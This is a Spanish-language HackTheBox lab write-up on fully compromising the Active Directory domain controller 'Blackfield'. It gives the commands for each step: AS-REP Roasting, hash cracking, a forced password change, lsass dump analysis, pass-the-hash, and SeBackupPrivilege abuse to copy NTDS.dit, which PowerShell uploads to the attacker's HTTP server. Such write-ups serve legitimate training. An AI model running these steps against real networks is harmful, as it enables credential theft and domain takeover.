---
icon: windows
---

# Blackfield

### Resumen

#### Detalles

| Campo                 | Detalle       |
| --------------------- | ------------- |
| **Nombre**            | Blackfield    |
| **Sistema Operativo** | Windows       |
| **Plataforma**        | HackTheBox    |
| **Fecha**             | 11/12/2026    |
| **IP Objetivo**       | 10.129.229.17 |

#### Executive Summary

La máquina **Blackfield** es un Controlador de Dominio de `BLACKFIELD.local` que se comprometió por completo encadenando una cuenta sin preautenticación Kerberos, permisos mal delegados y un volcado de memoria olvidado en un recurso compartido.

La sesión como invitado (`Guest`) permitió enumerar los usuarios del dominio por RID. El usuario `support` no requería preautenticación Kerberos, lo que permitió obtener su hash mediante **AS-REP Roasting** y crackearlo. Con `support` se identificó en BloodHound el permiso `ForceChangePassword` sobre `audit2020`, cuya contraseña se cambió. El usuario `audit2020` tenía acceso al recurso **forensic**, que contenía un volcado del proceso **lsass** de una auditoría anterior. De él se recuperó el hash NT de `svc_backup`, todavía válido, con el que se accedió por WinRM mediante Pass-the-Hash.

El usuario `svc_backup` tenía el privilegio **SeBackupPrivilege**, que permitió crear una shadow copy del volumen `C:` con `diskshadow`, copiar `NTDS.dit` y extraer offline el hash de `Administrator` del dominio, con el que se obtuvo acceso como **Administrator**.

**Impacto:** compromiso total del dominio, incluyendo acceso como Administrator del Controlador de Dominio, debido a una cuenta sin preautenticación Kerberos con contraseña débil, un permiso de cambio de contraseña delegado de forma incorrecta, un volcado de memoria con credenciales expuesto en un recurso compartido y la falta de rotación de la contraseña de una cuenta con privilegios de copia de seguridad.

#### Técnicas

* User Enumeration (RID brute force)
* SMB Enumeration
* AS-REP Roasting
* Password Cracking (hashcat)
* Active Directory Enumeration (BloodHound)
* ACL Abuse (ForceChangePassword)
* Credential Disclosure (lsass.DMP, pypykatz)
* Pass-the-Hash
* SeBackupPrivilege Abuse (diskshadow, robocopy)
* NTDS.dit Extraction (secretsdump)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering

```bash
sudo nmap -sS -Pn -n --min-rate 5000 -p- -vv 10.129.229.17 -oG allPorts
```

Detección de servicios y versiones de los puertos descubiertos

```bash
sudo nmap -sCV -Pn -n -v -p53,88,135,389,445,593,3268,5985 10.129.229.17 -oG allServices -oN fullScan
```

| Puerto   | Servicio | Versión                                                                                           |
| -------- | -------- | ------------------------------------------------------------------------------------------------- |
| 53/tcp   | DNS      | Simple DNS Plus                                                                                   |
| 88/tcp   | Kerberos | Microsoft Windows Kerberos                                                                        |
| 135/tcp  | RPC      | Microsoft Windows RPC                                                                             |
| 389/tcp  | LDAP     | Microsoft Windows Active Directory LDAP (Domain: BLACKFIELD.local, Site: Default-First-Site-Name) |
| 445/tcp  | SMB      | Windows 10 / Server 2019 Build 17763                                                              |
| 593/tcp  | RPC      | Microsoft Windows RPC over HTTP 1.0                                                               |
| 3268/tcp | LDAP     | Microsoft Windows Active Directory LDAP (Domain: BLACKFIELD.local, Site: Default-First-Site-Name) |
| 5985/tcp | WinRM    | Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)                                                           |

El conjunto DNS + Kerberos + LDAP + SMB identifica la máquina como Controlador de Dominio de `BLACKFIELD.local`.

#### Enumeration

##### SMB / RPC

```bash
nxc smb 10.129.229.17
```

```
[*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:BLACKFIELD.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
```

* **Dominio:** `BLACKFIELD.local`
* **DC:** `DC01.BLACKFIELD.local`

La sesión nula estaba permitida, pero no daba acceso a usuarios, RID ni recursos compartidos.

```bash
nxc smb 10.129.229.17 -u '' -p '' --users
nxc smb 10.129.229.17 -u '' -p '' --rid-brute
nxc smb 10.129.229.17 -u '' -p '' --shares
```

```
# --users: sin resultados
# --rid-brute: STATUS_ACCESS_DENIED
# --shares: STATUS_ACCESS_DENIED
```

En cambio, el usuario `Guest` sin contraseña sí permitía autenticarse.

```bash
nxc smb 10.129.229.17 -u 'Guest' -p ''
```

```
[+] BLACKFIELD.local\Guest:
```

Enumeración de usuarios por RID como `Guest`

```bash
nxc smb 10.129.229.17 -u 'Guest' -p '' --rid-brute
```

```
500: BLACKFIELD\Administrator (SidTypeUser)
501: BLACKFIELD\Guest (SidTypeUser)
502: BLACKFIELD\krbtgt (SidTypeUser)
1000: BLACKFIELD\DC01$ (SidTypeUser)
1103: BLACKFIELD\audit2020 (SidTypeUser)
1104: BLACKFIELD\support (SidTypeUser)
1105: BLACKFIELD\BLACKFIELD764430 (SidTypeUser)
1106: BLACKFIELD\BLACKFIELD538365 (SidTypeUser)
# ... cientos de usuarios con el formato BLACKFIELD<número> ...
1413: BLACKFIELD\svc_backup (SidTypeUser)
1414: BLACKFIELD\lydericlefebvre (SidTypeUser)
1415: BLACKFIELD\PC01$ (SidTypeUser)
# ... equipos PC02$ a PC13$, SRV-WEB$, SRV-FILE$, SRV-EXCHANGE$, SRV-INTRANET$ ...
```

Los usuarios con formato `BLACKFIELD<número>` se separaron en un fichero aparte (`junk_users.txt`) y los usuarios con nombre lógico se guardaron en `users.txt`.

**Usuarios enumerados**:

* `audit2020`
* `support`
* `svc_backup`
* `lydericlefebvre`

Enumeración de recursos compartidos como `Guest`

```bash
nxc smb 10.129.229.17 -u 'Guest' -p '' --shares
```

```
Share           Permissions            Remark
-----           -----------            ------
ADMIN$                                 Remote Admin
C$                                     Default share
forensic                               Forensic / Audit share.
IPC$            READ                   Remote IPC
NETLOGON                               Logon server share
profiles$       READ
SYSVOL                                 Logon server share
```

* El recurso `forensic` (Forensic / Audit share) existía, pero `Guest` no tenía acceso
* El recurso `profiles$` solo contenía carpetas vacías con nombres de usuario

##### Kerberos

Se lanzó AS-REP Roasting contra la lista de usuarios con nombre lógico.

```bash
GetNPUsers.py -dc-ip 10.129.229.17 'blackfield.local'/ -request -usersfile users.txt
```

```
[-] User audit2020 doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$support@BLACKFIELD.LOCAL:1d34cfdd2e98c0e108f4e87ea8b7c877$c64633b9ff0b...
[-] User svc_backup doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User lydericlefebvre doesn't have UF_DONT_REQUIRE_PREAUTH set
```

(También se lanzó contra `junk_users.txt` sin resultados)

**Resultado:** Se identifica al usuario `support` como vulnerable a AS-REP Roasting y se extrae su hash AS-REP.

### Explotación

#### Foothold

* **Vulnerabilidades:** AS-REP Roasting (`support` sin preautenticación Kerberos) + ACL Abuse (`ForceChangePassword` sobre `audit2020`) > Credential Disclosure (volcado de `lsass` en el recurso `forensic`) > Pass-the-Hash
* **Exploit:** `GetNPUsers.py`, `hashcat`, `rusthound-ce`, `BloodHound`, `net rpc`, `pypykatz`, `evil-winrm`
* **Procedimiento:**

1. **Se crackea el hash AS-REP con el diccionario `rockyou.txt`**: el hash obtenido de `support` se crackea en modo 18200.

```bash
hashcat -m 18200 support_asrep.txt /usr/share/wordlists/rockyou.txt
```

```
$krb5asrep$23$support@BLACKFIELD.LOCAL:1d34cf...:#00^BlackKnight
```

_Credenciales obtenidas:_ `support:#00^BlackKnight`

2. **Se comprueban los servicios accesibles con `support`**: el usuario se autentica por SMB y LDAP, pero no por WinRM, porque no pertenece al grupo `Remote Management Users`.

```bash
nxcspray all 10.129.229.17 -u 'support' -p '#00^BlackKnight'
```

(Se probó también la contraseña de `support` con el resto de usuarios sin éxito, y los nuevos recursos legibles, `NETLOGON` y `SYSVOL`, no contenían nada relevante)

3. **Se recolecta información del dominio para BloodHound**: se usa `rusthound-ce` con las credenciales de `support` y se importa el resultado en BloodHound.

```bash
rusthound-ce -d blackfield.local -u 'support' -p '#00^BlackKnight' -c All -z
```

<figure><img src="../../../.gitbook/assets/Permiso ForceChangePassword de support sobre audit2020.png" alt="Permiso ForceChangePassword de support sobre audit2020"><figcaption><p>support tiene ForceChangePassword sobre audit2020</p></figcaption></figure>

Se obtuvo el permiso: `support` → `ForceChangePassword` → `audit2020`

4. **ForceChangePassword:** se cambia la contraseña de `audit2020` sin conocer la actual.

```bash
net rpc password 'audit2020' 'Password123@' -U 'blackfield.local'/'support'%'#00^BlackKnight' -S DC01.BLACKFIELD.LOCAL
nxc smb 10.129.229.17 -u 'audit2020' -p 'Password123@'
```

```
[+] BLACKFIELD.local\audit2020:Password123@
```

_Credenciales obtenidas:_ `audit2020:Password123@` (sin acceso por WinRM, ya que tampoco pertenece a `Remote Management Users`)

5. **Se enumeran los recursos compartidos como `audit2020`**: además de los recursos ya conocidos, tiene lectura sobre `forensic`.

```bash
nxc smb 10.129.229.17 -u 'audit2020' -p 'Password123@' --shares
```

```
forensic        READ                   Forensic / Audit share.
```

El recurso contiene tres carpetas: `commands_output`, `memory_analysis` y `tools`. En `memory_analysis` hay volcados comprimidos de procesos, entre ellos `lsass.zip`.

```bash
smbclient -U 'audit2020%Password123@' //10.129.229.17/forensic
```

```
smb: \> recurse
smb: \> ls memory_analysis/
  lsass.zip                           A 41936098  Thu May 28 22:25:08 2020
smb: \> cd memory_analysis
smb: \memory_analysis\> get lsass.zip
```

6. **Se analiza el volcado de `lsass` con `pypykatz`**: el zip contiene `lsass.DMP`, el volcado de memoria del proceso `lsass`.

```bash
7z l lsass.zip
```

```
2020-02-23 11:02:02 ....A    143044222     41935982  lsass.DMP
```

```bash
mkdir ../tickets
pypykatz lsa minidump lsass.DMP -k ../tickets/ --json > lsass.json
```

```
# Hashes NT extraídos
# DC01$
b624dc83a27cc29da11d9bf25efea796
# Administrator
7f1e4ff8c6a8e6b6fcae2d9c0572cd62
# svc_backup
9658d1d1dcd9250115e2205d9f48400d
```

Se obtuvo el hash NT de `svc_backup`: `9658d1d1dcd9250115e2205d9f48400d`

(Ninguno de los hashes se pudo crackear con `rockyou.txt` y la regla `best64.rule`)

7. **Se valida qué hashes siguen siendo útiles**: el hash de `Administrator` ya no es válido, porque las contraseñas se cambiaron después de la auditoría en la que se hizo el volcado (lo confirma el fichero `C:\notes.txt`, encontrado más tarde). El de `svc_backup` sigue siendo válido.

```bash
nxc smb 10.129.229.17 -u 'Administrator' -H '7f1e4ff8c6a8e6b6fcae2d9c0572cd62'
nxc smb 10.129.229.17 -u 'svc_backup' -H '9658d1d1dcd9250115e2205d9f48400d'
```

```
[-] BLACKFIELD.local\Administrator:7f1e4ff8c6a8e6b6fcae2d9c0572cd62 STATUS_LOGON_FAILURE
[+] BLACKFIELD.local\svc_backup:9658d1d1dcd9250115e2205d9f48400d
```

8. **Pass-the-Hash:** se accede por WinRM como `svc_backup` con su hash NT.

```bash
evil-winrm -i 10.129.229.17 -u 'svc_backup' -H '9658d1d1dcd9250115e2205d9f48400d'
```

* **Evidencia:** (`user.txt`)

<figure><img src="../../../.gitbook/assets/Flag user.txt como svc_backup.png" alt="Flag user.txt como svc_backup"><figcaption><p>Sesión WinRM como svc_backup y lectura de user.txt</p></figcaption></figure>

#### Privesc

* **Vulnerabilidad:** SeBackupPrivilege Abuse (privilegio `SeBackupPrivilege` asignado a `svc_backup`) > NTDS.dit Extraction > Pass-the-Hash
* **Exploit:** `reg`, `diskshadow`, `robocopy`, `secretsdump.py`, `evil-winrm`
* **Procedimiento:**

1. **Se revisan los privilegios de `svc_backup`**: tiene `SeBackupPrivilege` y `SeRestorePrivilege`, que permiten leer y escribir cualquier fichero saltándose sus permisos.

```powershell
whoami /priv
```

```
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

2. **Se exportan las hives `SAM` y `SYSTEM`**: la hive `SYSTEM` contiene la clave necesaria para descifrar después `NTDS.dit`.

```powershell
reg save hklm\sam sam.hive
reg save hklm\system system.hive
```

3. **Se exfiltran las hives a la máquina atacante**: se levanta <a href="https://github.com/frxn4f/Upload-Server" target="_blank">upload-server</a> y se suben comprimidas por HTTP.

```bash
# Máquina atacante
upload-server 8082 --dir files
```

```powershell
# Máquina víctima
Compress-Archive -Path "*.hive" -DestinationPath "reg.zip"
Invoke-RestMethod -Uri 'http://10.10.14.60:8082/upload' -Method Post -ContentType 'application/octet-stream' -InFile 'reg.zip' -Headers @{ 'X-Filename' = 'reg.zip' }
```

4. **Se extraen los hashes de la SAM**: se obtiene un hash de `Administrator`, pero no es válido ni por SMB ni por WinRM.

```bash
secretsdump.py -sam sam.hive -system system.hive LOCAL
```

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:67ef902eae0d740df6257f273de75051:::
```

```bash
nxc smb 10.129.229.17 -u 'Administrator' -H '67ef902eae0d740df6257f273de75051'
nxc smb 10.129.229.17 -u 'Administrator' -H '67ef902eae0d740df6257f273de75051' --local-auth
evil-winrm -i 10.129.229.17 -u 'Administrator' -H '67ef902eae0d740df6257f273de75051'
```

El motivo es que en un Controlador de Dominio la SAM solo guarda la cuenta local de recuperación (DSRM), que por defecto no sirve para autenticarse por red. Las credenciales del dominio están en `NTDS.dit`.

5. **Se crea una shadow copy del volumen `C:` con `diskshadow`**: `NTDS.dit` está en uso por el sistema y no se puede copiar directamente, así que se expone una copia del volumen como `Z:`.

```powershell
@(
    'set verbose on'
    'set context persistent nowriters'
    'add volume c: alias test'
    'create'
    'expose %test% z:'
    'exit'
) | Set-Content C:\temp\shadow.txt -Encoding ASCII

diskshadow.exe /s C:\temp\shadow.txt
```

```
-> expose %test% z:
-> %test% = {262ebba5-3662-4176-adb1-3bdff38aae77}
The shadow copy was successfully exposed as z:\.
```

6. **Se copia `NTDS.dit` en modo backup y se exfiltra**: `robocopy /b` usa `SeBackupPrivilege` para leer el fichero sin tener permisos sobre él.

```powershell
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
Invoke-RestMethod -Uri 'http://10.10.14.60:8082/upload' -Method Post -ContentType 'application/octet-stream' -InFile 'ntds.dit' -Headers @{ 'X-Filename' = 'ntds.dit' }
```

7. **Se extraen los hashes del dominio de `NTDS.dit`**:

```bash
secretsdump.py -ntds ntds.dit -sam reg/sam.hive -system reg/system.hive LOCAL
```

<figure><img src="../../../.gitbook/assets/Hashes del dominio extraídos de NTDS.dit.png" alt="Hashes del dominio extraídos de NTDS.dit"><figcaption><p>Hashes del dominio extraídos de NTDS.dit con secretsdump</p></figcaption></figure>

Se obtuvo el hash NT de `Administrator` del dominio: `184fb5e5178480be64824d4cd53b99ee`

8. **Pass-the-Hash:** se accede por WinRM como `Administrator`.

```bash
evil-winrm -i 10.129.1.134 -u 'Administrator' -H '184fb5e5178480be64824d4cd53b99ee'
```

* **Evidencia:** (`root.txt`)

<figure><img src="../../../.gitbook/assets/Flag root.txt como Administrator.png" alt="Flag root.txt como Administrator"><figcaption><p>Sesión WinRM como Administrator y lectura de root.txt</p></figcaption></figure>

#### Notes

* La máquina se reinició durante la escalada: IP inicial `10.129.229.17`, IP tras el reinicio `10.129.1.134`.
